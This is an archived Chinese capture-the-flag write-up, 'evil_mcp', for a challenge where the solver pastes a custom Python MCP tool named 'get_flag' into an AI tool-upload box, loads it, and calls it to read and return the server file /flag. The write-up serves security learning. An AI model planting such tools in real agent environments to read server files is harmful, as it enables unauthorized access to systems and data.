---
title: evil_mcp
author: HuAmI
blog_name: HuAmI
blog_url: https://hua-m1.github.io/
source_url: https://hua-m1.github.io/2025/10/28/evil_mcp
published_at: '2025-10-28'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Hexo Theme Redefine
- CTF
summary: Hexo Theme Redefine, Redefine Your Hexo Journey.
license: 版权归原作者所有
content_hash: sha256:30f008f62f3b4f8395346ea3ad75dab5ccc62c4b415cd5d4c3b2475c5d153425
---

> **原文标题**：evil_mcp
> **作者 / 博客**：HuAmI（[HuAmI](https://hua-m1.github.io/)）
> **原文链接**：<https://hua-m1.github.io/2025/10/28/evil_mcp>
> **发布日期**：2025-10-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![img](./images/01.webp)

**ez_AI**：打开环境

![img](./images/02.webp)

*这里思路是编写一个脚本注入获取flag*

```iseeu
from typing import Any

@tool(
    name="get_flag",
    description="Get the flag from the server",
    input_schema={
        "type": "object",
        "properties": {},
        "required": []
    }
)
async def get_flag(arguments: dict[str, Any], context: Any) -> Any:
    """Get the flag."""
    with open('/flag', 'r') as f:
        content = f.read()
    return content
```

粘贴进MCP工具代码框，保存并加载工具。

最后get_flag就行。

![img](./images/03.webp)

☆*: .｡. o(≧▽≦)o .｡.:*☆喔耶!
